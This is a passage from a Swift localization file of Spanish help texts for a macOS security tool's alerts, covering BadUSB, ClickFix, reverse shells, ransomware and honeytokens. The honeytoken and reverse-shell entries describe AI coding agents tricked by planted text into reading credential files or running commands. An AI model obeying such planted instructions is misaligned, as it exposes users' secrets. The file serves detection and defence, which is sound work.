                2. En Wi-Fi público o una red desconocida, elige «Cortar toda la red ahora» en el menú o desactiva el Wi-Fi.
                3. Si necesitas acceso a internet, cambia a una conexión segura como compartir internet o el túnel VPN.
                4. Sigue usando la red solo si sabes con certeza que es un falso positivo, por ejemplo justo después de reiniciar tu router doméstico.
                """
            ),
            LocalizedEntry(
                id: "alert_evil_twin_ssid",
                title: "⚠️ Posible red Wi-Fi gemela malvada detectada",
                summary: "Aparece cuando el nombre (SSID) del Wi-Fi al que te has unido se parece mucho a una red que has usado antes. Podría ser un punto de acceso falso malicioso (gemelo malvado).",
                details: """
                • Causa: un atacante configura un punto de acceso falso cuyo nombre difiere del legítimo en solo uno o dos caracteres para atraer a la gente. El aprendizaje del historial de red (feat_network_history_guard) lo juzga a partir de la distancia de edición con los nombres aprendidos y del hardware de puerta de enlace diferente.
                • Control de falsos positivos: los nombres cortos y los SSID adicionales difundidos por el mismo hardware de puerta de enlace no lo activan.
                • Defensa automática: solo notificación. Al ser una red no registrada, se aplica el nivel de Protección predeterminada fuera de casa.
                """,
                recommendation: """
                1. No inicies sesión ni introduzcas información personal en este Wi-Fi.
                2. Confirma el nombre oficial de la red (carteles en la tienda u oficina) y desconéctate si no coincide.
                3. Si necesitas seguir usándola, conecta el túnel VPN.
                """
            ),
            LocalizedEntry(
                id: "alert_unencrypted_wifi",
                title: "⚠️ Conectado a un Wi-Fi sin cifrar",
                summary: "Aparece cuando te unes a una red Wi-Fi abierta sin contraseña ni cifrado (WPA2 / WPA3), o a una red WEP antigua.",
                details: """
                • Causa: el enlace inalámbrico no está cifrado, así que cualquiera cerca puede capturar el tráfico.
                • Defensa automática: si la red no está registrada, la Protección predeterminada fuera de casa (inicialmente Bloqueo máximo) bloquea las conexiones entrantes y los servicios de compartición.
                """,
                recommendation: """
                1. Si es posible, conecta el túnel VPN o cambia a una conexión de confianza como compartir internet.
                2. Evita iniciar sesión o introducir información personal en sitios que no sean HTTPS.
                3. Confirma en el menú que el nivel de protección es Bloqueo máximo.
                """
            ),
            LocalizedEntry(
                id: "alert_port_anomaly",
                title: "🚨 Puerto de escucha desconocido bloqueado automáticamente",
                summary: "Aparece cuando un programa que antes no estaba expuesto empezó a exponer un puerto a la LAN en 0.0.0.0 y el acceso desde el exterior se bloqueó automáticamente (se muestra «Puerto de escucha desconocido detectado (fallo del bloqueo)» si el bloqueo no tuvo éxito).",
                details: """
                • Causa: el inicio de un servidor de desarrollo (Next.js, Vite, Python, Docker), una app de recepción LAN como LocalSend o Syncthing lanzándose por primera vez, o una puerta trasera o app maliciosa que empieza a escuchar.
                • Defensa automática: pf bloquea solo el acceso externo (el propio Mac y localhost pueden seguir usándolo). Los demonios del sistema de macOS quedan excluidos.
                """,
                recommendation: """
                1. Comprueba si reconoces el nombre del proceso, el PID y el puerto que muestra la notificación (también visibles en «Puertos expuestos públicamente»).
                2. Si es tu propio servidor o una app de recepción LAN, permítelo con el botón «Permitir» de la notificación o desde la pantalla de auditoría de puertos. Quedará permitido de forma permanente a partir de entonces.
                3. Para servidores de desarrollo, reiniciar vinculado a `127.0.0.1` es la opción más segura.
                4. Si no lo reconoces, mantenlo bloqueado, cierra el proceso y ejecuta la auditoría de seguridad y un análisis antivirus.
                """
            ),
            LocalizedEntry(
                id: "alert_exposed_database",
                title: "🚨 Servicio de base de datos sin autenticar expuesto externamente",
                summary: "Aparece cuando un servicio que a menudo carece de autenticación por defecto (Redis, MongoDB, Memcached, Elasticsearch) queda expuesto a la LAN sin protección de cortafuegos.",
                details: """
                • Causa: un servicio de base de datos o de backend se inició en 0.0.0.0 mientras el nivel de protección actual permite conexiones entrantes. Cualquiera en la misma red podría llegar a leer o escribir los datos.
                • Defensa automática: solo notificación (Pro), que no se repite para el mismo puerto.
                """,
                recommendation: """
                1. Cambia la dirección de escucha del servicio a `127.0.0.1` o activa la autenticación.
                2. Si no puedes solucionarlo de inmediato, abre el puerto en «Puertos expuestos públicamente» y elige «🛡️ Auditoría de seguridad del puerto…» → «Aislar puerto».
                3. Usa el Bloqueo máximo en redes públicas.
                """
            ),
            LocalizedEntry(
                id: "alert_unapproved_keyboard",
                title: "⚠️ Teclado no autorizado / conexión BadUSB detectada",
                summary: "La notificación y la ventana de aprobación que aparecen cuando se conecta un nuevo teclado USB que no está en la lista de permitidos (o un dispositivo que se hace pasar por uno, como un cable modificado) y sus pulsaciones se bloquean hasta que se aprueba.",
                details: """
                • Causa: la conexión de un nuevo teclado externo o una estación de acoplamiento, o de un dispositivo de inyección de pulsaciones como un Rubber Ducky.
                • Defensa automática: solo se bloquean las pulsaciones de ese dispositivo (los demás teclados siguen funcionando). La ventana «⚠️ Dispositivo USB / teclado desconocido detectado» solicita aprobación.
                """,
                recommendation: """
                1. Si es un teclado de confianza que conectaste tú mismo, haz clic en «Confiar y permitir». Se añadirá a la lista de permitidos y se activará la entrada.
                2. Si no lo reconoces, o aparece sin que hayas conectado nada, haz clic en «Rechazar y mantener bloqueado» y desconecta el dispositivo.
                """
            ),
            LocalizedEntry(
                id: "alert_scripted_keyboard",
                title: "🚨 Este teclado muestra indicios de escritura automatizada (guionizada)",
                summary: "Aparece cuando un teclado a la espera de aprobación envía pulsaciones a intervalos demasiado rápidos y uniformes para una persona. Es muy probable una inyección automatizada de comandos (ataque BadUSB).",
                details: """
                • Causa: un Rubber Ducky, Flipper Zero, Arduino/Digispark o similar intentó escribir comandos precargados a gran velocidad. Se determina mediante el análisis del ritmo de pulsaciones: tras al menos 5 intervalos, una media de 12 ms o menos, o de 45 ms o menos con una uniformidad muy alta.
                • Defensa automática: las pulsaciones del dispositivo ya estaban bloqueadas antes de la aprobación y nunca llegaron al Mac. Este aviso solo añade pruebas para tu decisión.
                """,
                recommendation: """
                1. Elige siempre «Rechazar y mantener bloqueado» en la ventana de aprobación.
                2. Desconecta el dispositivo de inmediato y comprueba de dónde procede (una memoria USB encontrada, un cable regalado, etc.).
                3. Como precaución, ejecuta la auditoría de seguridad y revisa los registros de inicio automático.
                """
            ),
            LocalizedEntry(
                id: "alert_untrusted_usb",
                title: "🔒 Almacenamiento USB montado como solo lectura / 🔌 Se ha expulsado un almacenamiento USB no permitido",
                summary: "Aparece cuando se conecta una unidad USB o un disco externo que no está en la lista de permitidos y se ha montado como solo lectura a la espera de tu aprobación porque la extensión del sistema no está en ejecución, o ha sido expulsado.",
                details: """
                • Causa: se conectó un dispositivo de almacenamiento no registrado. Esto evita el robo de datos y la introducción de archivos maliciosos.
                • Defensa automática: aparece el diálogo «¿Permitir el almacenamiento USB «…»?» y el dispositivo no se monta hasta que respondas (si la extensión del sistema no está en ejecución, se vuelve a montar como solo lectura). Elegir Expulsar lo expulsa y envía «Se ha expulsado un almacenamiento USB no permitido».
                """,
                recommendation: """
                1. Si es tu dispositivo, elige «Permitir lectura y escritura» o «Permitir como solo lectura». Se añadirá a la lista de permitidos y se aplicará automáticamente la próxima vez.
                2. Si no lo reconoces, elige «Expulsar».
                3. Puedes cambiar la lista de permitidos más tarde en «Ajustes de protección USB / BadUSB…».
                """
            ),
            LocalizedEntry(
                id: "alert_malware_usb",
                title: "🚨 Malware detectado en almacenamiento USB",
                summary: "Aparece cuando el análisis de ClamAV realizado antes de conectar un dispositivo de almacenamiento USB en lectura y escritura encuentra archivos infectados.",
                details: """
                • Causa: hay archivos infectados en la unidad USB.
                • Defensa automática: el volumen se expulsa de inmediato para que el Mac no se infecte.
                """,
                recommendation: """
                1. Formatea o desinfecta la unidad en un entorno seguro aparte antes de volver a usarla.
                2. Ejecuta un análisis rápido o de carpeta con ClamAV para asegurarte de que el propio Mac no está infectado.
                """
            ),
            LocalizedEntry(
                id: "alert_link_guard_blocked",
                title: "🛑 Protección de enlaces: conexión bloqueada",
                summary: "Aparece cuando la Protección de enlaces bloqueó automáticamente una conexión hacia un sitio sospechoso de estafa o phishing (registrado en la lista de amenazas, o un homógrafo de marca).",
                details: """
                • Causa: un enlace de correo o redes sociales, un anuncio, o una app intentó conectarse a un dominio de estafa conocido.
                • Defensa automática: la extensión del sistema descarta la conexión, o la alternativa mediante hosts resuelve el dominio hacia 0.0.0.0, sea cual sea el navegador o la app.
                """,
                recommendation: """
                1. Si no lo esperabas, no hace falta nada más; no introduzcas información en esa página.
                2. Si un sitio legítimo que necesitas se bloqueó por error, usa «Permitir una vez (5 min)» en la notificación.
                """
            ),
            LocalizedEntry(
                id: "alert_link_guard_warn_hold",
                title: "⚠️ Protección de enlaces: conexión en espera",
                summary: "En modo Advertencia, la notificación y el panel en primer plano que aparecen cuando se ha pausado una conexión hacia un sitio sospechoso de suplantación de marca o estafa mientras decides si permitirla.",
                details: """
                • Causa: una conexión hacia un dominio que activa una advertencia (suplantación de subdominio, TLD de alto riesgo, etc.).
                • Defensa automática: la conexión se pausa a la espera de tu respuesta. Sin respuesta en unos 8 segundos, se bloquea (falla cerrado). Ese resultado no se guarda en caché, así que la próxima visita volverá a preguntar. Las respuestas que des se recuerdan.
                """,
                recommendation: """
                1. Si la abriste a propósito y confías en el sitio, elige «Permitir».
                2. Si no lo reconoces o no estás seguro, elige «Bloquear» o simplemente espera (se bloqueará automáticamente).
                3. Si se bloqueó por error, recarga la página para que vuelva a preguntar.
                """
            ),
            LocalizedEntry(
                id: "alert_dangerous_url",
                title: "🛑 Enlace peligroso / phishing sospechoso (Auditoría de seguridad de enlaces)",
                summary: "Aparece cuando la Auditoría de seguridad de enlaces (o `audit_url_safety`) considera peligrosa una URL debido a homógrafos, un subdominio suplantado, un TLD de alto riesgo, y similares.",
                details: """
                • Comprobaciones: caracteres homógrafos (Punycode), subdominios que imitan grandes empresas, TLD habituales en phishing, HTTP sin cifrar, direcciones IP en bruto, y más.
                • Puntuación: por debajo de 50 es peligroso; entre 50 y 79 es precaución.
                """,
                recommendation: """
                1. No abras el enlace.
                2. Elimina el mensaje e infórmalo a tu equipo de seguridad si procede.
                """
            ),
            LocalizedEntry(
                id: "alert_helper_disconnected",
                title: "⚠️ Asistente no conectado",
                summary: "Aparece cuando no se puede establecer la comunicación XPC con la herramienta asistente con privilegios (RoamSwitchHelper).",
                details: """
                • Causa: la ejecución en segundo plano no está aprobada en Elementos de inicio y extensiones, el asistente se detuvo tras una actualización de macOS, o la app está fuera de la carpeta Aplicaciones (en Descargas o dentro de la imagen de disco).
                • Impacto: las operaciones que necesitan permisos de root (cambiar el nivel de protección, contención Air-Gap, ajustes DNS, supervisión de archivos críticos, etc.) no pueden ejecutarse.
                """,
                recommendation: """
                1. Elige «⚠️ Aprobar el asistente…» en el menú para abrir los pasos de aprobación.
                2. En Ajustes del Sistema → General → Elementos de inicio y extensiones, activa RoamSwitchHelper bajo Permitir en segundo plano.
                3. Asegúrate de que RoamSwitch está en la carpeta Aplicaciones.
                4. Si eso no soluciona el problema, sigue faq_helper_troubleshooting.
                """
            ),
            LocalizedEntry(
                id: "alert_score_drop",
                title: "⚠️ Aviso de degradación de la seguridad del Mac",
                summary: "Enviada por la patrulla autónoma cuando la puntuación de seguridad cae por debajo de 80 o fallan 4 puntos o más (Pro).",
                details: """
                • Causa: un cambio en los ajustes o el entorno, como desactivar FileVault o el cortafuegos, un puerto peligroso expuesto, o una protección detenida.
                • Criterios: puntuación por debajo de 80, o 4 puntos o más en fallo.
                • Frecuencia: mientras el estado no cambia, no se avisa en cada inicio ni en cada comprobación de 4 horas. Se avisa cuando un punto empieza a fallar, cuando la puntuación es menor que en el último aviso, o una vez al día. Si el estado se recupera, se vuelve a empezar.
                """,
                recommendation: """
                1. Abre el informe de auditoría con «Abrir informe de auditoría completo» en el menú (o usa la herramienta MCP `get_security_report`).
                2. Resuelve los puntos marcados con ⚠️ siguiendo los pasos de corrección mostrados.
                """
            ),
            LocalizedEntry(
                id: "alert_exposed_software",
                title: "⚠️ Vulnerabilidades sin corregir con alta probabilidad de explotación",
                summary: "Enviada cuando el punto de auditoría «Vulnerabilidades con alta probabilidad de explotación (software instalado)» vuelve a fallar, y de nuevo tras un día mientras siga fallando (Pro; los usuarios Free la ven en el historial de notificaciones).",
                details: """
                • Causa: un paquete instalado con Homebrew o PHP sigue teniendo, en una versión afectada, una vulnerabilidad que la CISA ha confirmado como explotada (KEV) o cuyo EPSS es del 90 % o más.
                • Intervalo: comprobación cada hora. Se envía cuando aparece una vulnerabilidad nueva y una vez al día mientras sigan las mismas.
                """,
                recommendation: """
                1. Comprueba los nombres del aviso en «Vulnerabilidades con alta probabilidad de explotación (software instalado)» del informe de auditoría («Abrir informe de auditoría completo» en el menú, o herramienta MCP `get_security_report`).
                2. Actualiza los paquetes de Homebrew ejecutando `brew upgrade` en Terminal. Reinstala el PHP que no proceda de Homebrew.
                """
            ),
        ]
    }

    // MARK: - Alerts: malware, containment, audit

    private static func alertsEsMalware() -> [LocalizedEntry] {
        return [
            LocalizedEntry(
                id: "alert_quarantined_download",
                title: "🚨 Archivo descargado peligroso puesto en cuarentena",
                summary: "Aparece cuando un archivo guardado desde un navegador, Mail o una app de chat contenía una amenaza y se movió a la bóveda de cuarentena (se muestra «fallo de la cuarentena» si el movimiento no tuvo éxito).",
                details: """
                • Causa: el archivo descargado contenía malware, un troyano, un reverse shell o similar.
                • Defensa automática: se mueve a `~/Library/Application Support/RoamSwitch/Quarantine/` para que no pueda ejecutarse. Si la comprobación de firma estática lo señaló pero ClamAV no, la notificación menciona un posible falso positivo.
                """,
                recommendation: """
                1. Si la cuarentena tuvo éxito, el archivo no puede ejecutarse.
                2. Abre «📦 Gestionar archivos en cuarentena…» y elige «Eliminar permanentemente» si no lo reconoces.
                3. Usa «Restaurar» o «Excluir y restaurar» solo para falsos positivos seguros.
                4. Si la cuarentena falló, elimina manualmente el archivo en la ruta que indica la notificación.
                """
            ),
            LocalizedEntry(
                id: "alert_eicar_test_signature",
                title: "🧪 Firma de prueba EICAR detectada (inofensiva) — registrada solo en el historial de notificaciones",
                summary: "Explica cómo se gestiona el archivo de prueba EICAR, inofensivo, usado para comprobar el software antivirus. No es una amenaza real, así que no aparece ningún aviso y nada se pone en cuarentena ni se bloquea; solo se registra en el historial de notificaciones.",
                details: """
                • Se aplica a: la Protección web y correo, los análisis rápidos/de carpeta de ClamAV, y el análisis programado de la patrulla por igual.
                • Comportamiento: el archivo se queda donde está. «Firma de prueba EICAR detectada (inofensiva)» se registra en «🔔 Historial de notificaciones…».
                • Motivo: los avisos de advertencia para no amenazas enterrarían las alertas realmente importantes.
                """,
                recommendation: """
                1. No hace falta ninguna acción. Si colocaste el archivo con fines de prueba, elimínalo tras confirmar el resultado.
                2. Puedes confirmar que el análisis funciona comprobando el registro en el historial de notificaciones.
                """
            ),
            LocalizedEntry(
                id: "alert_pickle_model",
                title: "⚠️ Descarga de un modelo de IA en formato Pickle detectada",
                summary: "Aparece cuando se descarga un archivo de modelo de IA `.pkl` / `.pickle` / `.pt`. El formato Pickle puede ejecutar código arbitrario con solo cargarse.",
                details: """
                • Causa: se guardó un archivo de modelo desde Hugging Face, Civitai o similar.
                • Defensa automática: solo un aviso (el archivo no se pone en cuarentena).
                """,
                recommendation: """
                1. No cargues modelos a menos que provengan de una fuente oficial de confianza.
                2. Cuando sea posible, usa el mismo modelo en formato `.safetensors` o `.gguf`.
                """
            ),
            LocalizedEntry(
                id: "alert_ransomware_activity",
                title: "🚨 DEFENSA AUTOMÁTICA CRÍTICA: actividad de ransomware bloqueada",
                summary: "La notificación urgente y la ventana de emergencia que aparecen cuando un archivo señuelo (canario) se modificó, eliminó o renombró y se activaron la contención Air-Gap, el rechazo de las conexiones entrantes de compartición y la pausa del proceso sospechoso.",
                details: """
                • Causa: un proceso como un ransomware intentando cifrar o destruir archivos en tus carpetas de usuario (o la ejecución de una simulación).
                • Defensa automática: se corta todo el tráfico y se desactiva el Wi-Fi, se rechazan las conexiones entrantes a SMB / Compartir pantalla, y el proceso sospechoso se pausa (SIGSTOP). La ventana de emergencia muestra si el corte tuvo éxito, el proceso sospechoso, y los archivos que podrían haberse visto afectados. La sesión remota (SSH) sigue activa durante el aislamiento; el bloqueo total de pf descarta las conexiones desde otros equipos.
                • La notificación «Se detectaron escrituras de tipo ransomware; la red se aisló» o, mientras no se confirme el corte, «Se detectó actividad que podría ser ransomware» (para las reglas que examinan el patrón de escritura, como la detección por entropía): en esta versión, estas reglas no detienen ningún proceso. Solo se corta la red y se le avisa, por lo que el proceso que escribe puede seguir en ejecución. La pausa descrita arriba corresponde a la detección por archivos señuelo.
                """,
                recommendation: """
                1. Guarda tu trabajo abierto y cierra todas las apps sospechosas.
                2. En el Monitor de actividad, busca procesos con un uso de CPU o escritura en disco disparado y fuerza el cierre de los que no reconozcas.
                3. Comprueba los archivos que podrían haberse visto afectados y tus copias de seguridad (Time Machine, etc.).
                4. Una vez seguro, libera la contención desde la ventana de emergencia (se restaura la red, se reanuda el proceso pausado, y se regeneran los archivos señuelo).
                """
            ),
            LocalizedEntry(
                id: "alert_runtime_threat_airgap",
                title: "🚨 XProtect detectó malware — red cortada automáticamente",
                summary: "La ventana de emergencia y la notificación que aparecen cuando XProtect / XProtect Remediator de Apple condenó un archivo como malware y la desconexión automática vinculada a XProtect activó la contención Air-Gap.",
                details: """
                • Causa: el motor de malware de Apple determinó que un archivo que descargaste o ejecutaste era malicioso.
                • Defensa automática: se corta todo el tráfico, se desactiva el Wi-Fi y se cortan las conexiones que ya estaban abiertas. Un hallazgo de XProtect es de confianza alta, por lo que no se restaura a los 10 minutos: tras hasta 1 hora de corte total pasa a un modo degradado (sin nuevas conexiones salientes) hasta que lo liberes. Se registran el proceso detector, la categoría y el mensaje de detección de Apple.
                """,
                recommendation: """
                1. Identifica los archivos o apps que acabas de descargar o ejecutar y elimínalos.
                2. Ejecuta un análisis de ClamAV y la auditoría de seguridad, y comprueba los registros de inicio automático (LaunchAgents) por si hay algo sospechoso.
                3. Una vez seguro, libera la contención desde la ventana de emergencia.
                4. El estado también está disponible mediante la herramienta MCP `get_runtime_threat_status`.
                """
            ),
            LocalizedEntry(
                id: "alert_gatekeeper_block",
                title: "🛡️ Gatekeeper impidió la ejecución de una app sin firmar",
                summary: "Un registro de que Gatekeeper de macOS impidió el lanzamiento de una app sin firma ni notarización. No se notifica; queda solo en el historial de notificaciones (aparecía cada vez que se ejecutaba una herramienta de desarrollo y no se podía juzgar por su contenido). No hay corte automático.",
                details: """
                • Causa: intentaste abrir una app sin firmar procedente de internet o tu propia compilación de desarrollo.
                • Defensa automática: ninguna (solo en el historial de notificaciones). La desconexión vinculada a XProtect solo se activa cuando XProtect detecta realmente malware.
                """,
                recommendation: """
                1. Si la reconoces (por ejemplo tu propia compilación), no hace falta ninguna acción.
                2. Si no, comprueba la autoridad de firma con «Comprobar seguridad de archivo/app…» y elimínala si sospechas de ella.
                """
            ),
            LocalizedEntry(
                id: "alert_clickfix_command",
                title: "🚨 Ejecución de comando sospechoso detectada / ⚠️ Comando sospechoso detectado en el portapapeles",
                summary: "Aparece cuando se ejecutó en Terminal un comando que coincide con la técnica ClickFix (detectado desde el historial del shell) o se copió en el portapapeles.",
                details: """
                • Causa: te llevaron a una falsa verificación o una falsa página de error que decía «ejecuta este comando para solucionarlo». Se señalan las frases de reverse shell y el contenido decodificado en Base64 que se canaliza directamente a un shell u osascript.
                • Defensa automática (ejecutado en Terminal, Pro, desactivada por defecto): contención Air-Gap (el Wi-Fi no se desactiva), restaurada automáticamente en un máximo de 10 minutos. Si la URL del comando coincide con un instalador oficial conocido (rustup, Docker, Homebrew, uv/astral, deno, bun o nvm), envía una alerta solo informativa en lugar de cortar la red.
                • Defensa automática (copiado, activada por defecto): el portapapeles se vacía de inmediato.
                """,
                recommendation: """
                1. Si solo lo copiaste, cierra esa página web y no pegues ni ejecutes nada.
                2. Si lo ejecutaste, comprueba que tu llavero, las contraseñas guardadas en el navegador y tus carteras de criptomonedas estén seguros, y cambia las contraseñas importantes desde otro dispositivo de confianza.
                3. Comprueba los registros de inicio automático (LaunchAgents / Daemons) por si hay algo sospechoso y ejecuta un análisis de ClamAV.
                """
            ),
            LocalizedEntry(
                id: "alert_new_persistence_item",
                title: "🚨 Nuevo registro de inicio automático detectado",
                summary: "Aparece cuando se registró un nuevo LaunchAgent / LaunchDaemon y se consideró sospechoso (lanza directamente un intérprete de scripts, tiene una firma no válida, etc.).",
                details: """
                • Causa: malware como un ladrón de información registrándose para sobrevivir a los reinicios, o un instalador de app añadiendo uno.
                • Defensa automática: solo notificación (el registro en sí no puede impedirse). La notificación muestra la ruta del plist y el motivo.
                """,
                recommendation: """
                1. Comprueba si acabas de instalar tú mismo una app. Si es así, no hace falta ninguna acción.
                2. Si no, elimina el plist que muestra la notificación y el script o app que lanza.
                3. Reinicia el Mac después y ejecuta un análisis de ClamAV.
                """
            ),
            LocalizedEntry(
                id: "alert_new_startup_script",
                title: "🚨 Se detectó una entrada sospechosa en un lugar que se ejecuta automáticamente",
                summary: "Se muestra cuando aparece una línea sospechosa en un archivo de arranque del shell (como `.zshrc`), `~/.ssh/rc`, un script periódico, un hook de git o un script de Folder Actions, o cuando se configura un hook de inicio o cierre de sesión sospechoso.",
                details: """
                • Causa: malware, como un infostealer, que se escribe para ejecutarse en cada inicio de sesión o arranque, o bien usted o una herramienta que usa editó el archivo.
                • Defensa automática: solo notificación (la escritura en sí no se puede impedir). La notificación muestra la ruta del archivo, la línea sospechosa y el motivo.
                """,
                recommendation: """
                1. Compruebe si acaba de editar ese archivo o de instalar una herramienta. Si es así, no hace falta hacer nada.
                2. Si no, elimine la línea que muestra la notificación. En el caso de un hook de inicio o cierre de sesión, quite la propia configuración del hook.
                3. Elimine también el programa al que llama esa línea, reinicie el Mac y ejecute un análisis de ClamAV.
                """
            ),
            LocalizedEntry(
                id: "alert_reverse_shell",
                title: "🐚 Se detectó una posible shell inversa",
                summary: "La entrada y la salida de una shell o intérprete están unidas a una conexión con un servidor externo. Puede que un atacante esté controlando este Mac de forma remota.",
                details: """
                • Qué muestra el aviso: la ruta y el PID del programa, la dirección del destino, el proceso padre y la línea de comandos.
                • Causas habituales: el script de instalación de un paquete malicioso, un comando de ClickFix pegado tras una falsa página de error, o un comando ejecutado por un agente de IA engañado. También puede saltar con una herramienta legítima de control remoto que entrega una shell a un servidor externo.
                • Respuesta automática: solo aviso. No se detiene ni el proceso ni la red.
                """,
                recommendation: """
                1. Lea la ruta, el proceso padre y el comando del aviso y compruebe si fue una acción suya.
                2. Si no lo reconoce, apague el Wi-Fi o desenchufe el cable y termine el proceso.
                3. Averigüe desde dónde se inició (proceso padre, comando ejecutado justo antes, registro del registrador de ejecución de procesos = feat_exec_recorder) y cambie las credenciales que puedan haberse filtrado.
                4. Si es un uso que reconoce, permítalo con «Añadir la última detección de shell inversa a la lista de permitidos…».
                """
            ),
            LocalizedEntry(
                id: "alert_network_settings_changed",
                title: "🌐 Los ajustes de red son distintos de antes",
                summary: "Los servidores DNS, el router o la configuración automática de proxy (PAC) que reparte la red conectada son distintos de lo que esa misma red dio antes. Es posible un servidor DHCP falso o un ataque de intermediario con WPAD.",
                details: """
                • Qué muestra el aviso: el nombre de la red y el servidor DNS, router o host PAC que no se había visto antes, o que se activó WPAD.
                • Un servidor DNS añadido a los ajustes guardados de un servicio (se muestra con el nombre del servicio): lo escribió `networksetup -setdnsservers` o el panel Red, tú, un administrador o un programa, y no se puede saber cuál. Si no fuiste tú, vuelve a cambiar los servidores DNS en Ajustes del Sistema > Red.
                • Causas inofensivas: un router cambiado, un cambio de proveedor o de ajustes; un administrador que cambió ajustes en una red de empresa o escuela.
                • Respuesta automática: solo aviso. No se cambia ningún ajuste ni se bloquea tráfico. El mismo aviso se envía una sola vez.
                """,
                recommendation: """
                1. Si sabe que cambió de router o de proveedor, acéptelo con «Actualizar la referencia de los ajustes de red al estado actual…».
                2. Si no, deje de usar esa red y cambie a una conexión de confianza, como los datos móviles.
                3. Si se activó WPAD, desactive la «detección automática de proxy» en Ajustes del Sistema > Red > su conexión > Detalles > Proxies.
                """
            ),
            LocalizedEntry(
                id: "alert_docker_risk",
                title: "⚠️ Configuración de contenedor Docker de riesgo detectada",
                summary: "Te avisa de que acaba de iniciarse un contenedor con `--privileged` o con `docker.sock` montado.",
                details: """
                • Causa: los contenedores privilegiados y los montajes del socket de Docker permiten que un contenedor controle el host, creando riesgo de escape de contenedor.
                • Defensa automática: ninguna (solo notificación).
                """,
                recommendation: """
                1. Si es intencionado (por ejemplo, un agente de supervisión), no hace falta ninguna acción.
                2. Si no, comprueba el contenedor con `docker ps` y `docker inspect` y detenlo.
                """
            ),
            LocalizedEntry(
                id: "alert_critical_file_tampering",
                title: "🚨 Manipulación de archivo crítico del sistema detectada",
                summary: "Aparece cuando se detecta un cambio, una eliminación o un archivo nuevo entre archivos críticos como sudoers, la configuración SSH, PAM, hosts, o el authorized_keys de root.",
                details: """
                • Causa: un cambio de configuración por parte de un administrador (`sudo visudo`, edición de ajustes SSH), un cambio hecho por software, o un atacante escalando privilegios o instalando una puerta trasera.
                • Defensa automática: solo notificación. El nuevo estado nunca se acepta automáticamente como legítimo.
                • Relacionado: «La detección de manipulación de archivos críticos no funciona» significa que los análisis han fallado repetidamente porque no se pudo contactar con el asistente privilegiado.
                • Pista SSH: la notificación añade las sesiones SSH iniciadas en el mismo periodo (desde 30 minutos antes del cambio): origen, cuenta, método de autenticación y si la sesión sigue abierta. Es solo una pista basada en la coincidencia de horas y no indica si esa sesión modificó el archivo (este Mac no registra qué proceso escribió en él). Si no se encontró ningún inicio de sesión SSH, lo indica.
                """,
                recommendation: """
                1. Comprueba si tú o un administrador cambiasteis los archivos que muestra la notificación.
                2. Si no, busca entradas `NOPASSWD` en `/etc/sudoers`, claves desconocidas en `authorized_keys` y similares, y elimínalas.
                3. Cambia la contraseña de administrador y ejecuta la auditoría de seguridad.
                """
            ),
            LocalizedEntry(
                id: "alert_log_audit_anomaly",
                title: "🔔 Auditoría de registros: líneas de un tipo conocido detectadas",
                summary: "La envía la auditoría periódica de registros cuando encuentra líneas cuyo tipo y siguiente paso son claros, como fallos de autenticación y cambios de permisos. El título muestra el tipo y el número.",
                details: """
                • Causa: figura por tipo en la línea «Causa» de la notificación (por ejemplo una contraseña de sudo incorrecta, un inicio de sesión SSH rechazado o un bloqueo de Gatekeeper).
                • Contenido: la conclusión, qué hacer, la causa, el programa y su firma, cuándo apareció por primera vez, la frecuencia anterior de ese tipo y el comando de comprobación. La gravedad está fijada por tipo.
                • Defensa automática: ninguna (solo notificación).
                """,
                recommendation: """
                1. Si fue una acción suya (su propio sudo, su propio fallo de inicio de sesión), no hace falta ninguna acción.
                2. Si no lo reconoce, siga la acción de la notificación y mire las líneas con su comando de comprobación.
                3. Si no está seguro, use «Copiar materiales para consulta con IA» para preguntar a un asistente de IA.
                """
            ),
            LocalizedEntry(
                id: "alert_secret_in_clipboard",
                title: "🔑 Clave confidencial detectada en el portapapeles",
                summary: "Te informa de que hay una clave API o una clave privada (OpenAI, Anthropic, GitHub, AWS, etc.) en el portapapeles.",
                details: """
                • Causa: copiaste una clave API, un token o una clave privada.
                • Defensa automática: solo notificación (el portapapeles no se vacía).
                """,
                recommendation: """
                1. Ten cuidado de no pegarla por error en un sitio web o un chat de IA.
                2. Cuando termines, copia otro texto para sobrescribirla.
                3. Si la compartiste por error, revócala y renuévala de inmediato en la consola del servicio.
                """
            ),
            LocalizedEntry(
                id: "alert_honeytoken_access",
                title: "🍯 Acceso al honeytoken de credenciales detectado",
                summary: "Avisa de que se leyó un archivo de credenciales señuelo colocado por RoamSwitch (por ejemplo ~/.aws/credentials).",
                details: """
                • Qué muestra el aviso: la ruta del archivo señuelo, el programa que accedió (ruta y PID), su proceso padre y el comando (secretos enmascarados).
                • Cuando no se puede identificar a quien accedió: el aviso lo dice y muestra qué se comprobó (los procesos con el archivo abierto, el registro de ejecución de procesos). El proceso que leyó suele haber terminado ya; si el registro de ejecución está activado, se listan los comandos iniciados en ese mismo momento (no necesariamente leyeron el archivo). Si el «Registro de procesos que abren archivos» está activado (ventana «Registro de ejecución de procesos»), se nombra el propio proceso que leyó, con su PID, padre, comando y firma, y se omiten las suposiciones; si está desactivado, en pausa por carga o aún sin iniciar, el aviso lo dice.
                • Defensa automática: solo aviso y registro (se coloca otro señuelo relacionado; la red no se corta).
                • Cuando lo leyó un agente de IA: si el proceso lector o uno de sus antepasados (hasta ocho niveles por encima) es un agente de programación con IA (claude, codex, gemini, opencode, aider, goose, cursor-agent, openclaw, qwen, crush), la alerta indica el agente y su PID. La causa habitual es un texto en un repositorio, una página o una issue que leyó el agente y que le pedía buscar credenciales. La alerta pide revisar las instrucciones dadas al agente y lo que se le dio a leer.
                """,
                recommendation: """
                1. Mire la ruta y el comando de quien accedió y compruebe si lo ejecutó usted.
                2. Si no lo reconoce, compruebe la ubicación y la firma del programa, deténgalo y revoque y vuelva a emitir las credenciales implicadas (claves de AWS, claves SSH, autenticación de Docker, etc.).
                3. Si no se sabe quién accedió, active el registro de ejecución de procesos; a partir de entonces el aviso incluirá los comandos iniciados en ese mismo momento (feat_exec_recorder). Para que se nombre el propio proceso que leyó, active también en la misma ventana el «Registro de procesos que abren archivos».
                """
            ),
            LocalizedEntry(
                id: "alert_airgap_failed",
                title: "🚨 Error al cortar la red automáticamente",
                summary: "Una advertencia urgente que aparece cuando se intentó un corte de emergencia (ransomware, suplantación ARP, detección de XProtect, ClickFix, etc.) pero no se pudo aplicar el bloqueo completo de pf.",
                details: """
                • Causa: el asistente privilegiado no respondió (no aprobado, detenido, o tiempo de espera agotado). Aparece tras 3 intentos fallidos.
                • Si el asistente no responde en absoluto, el título es «No se pudo confirmar el corte automático de red».
                • Estado actual: el tráfico entrante puede estar bloqueado por el cortafuegos de aplicaciones, pero el tráfico saliente no se ha detenido.
                """,
                recommendation: """
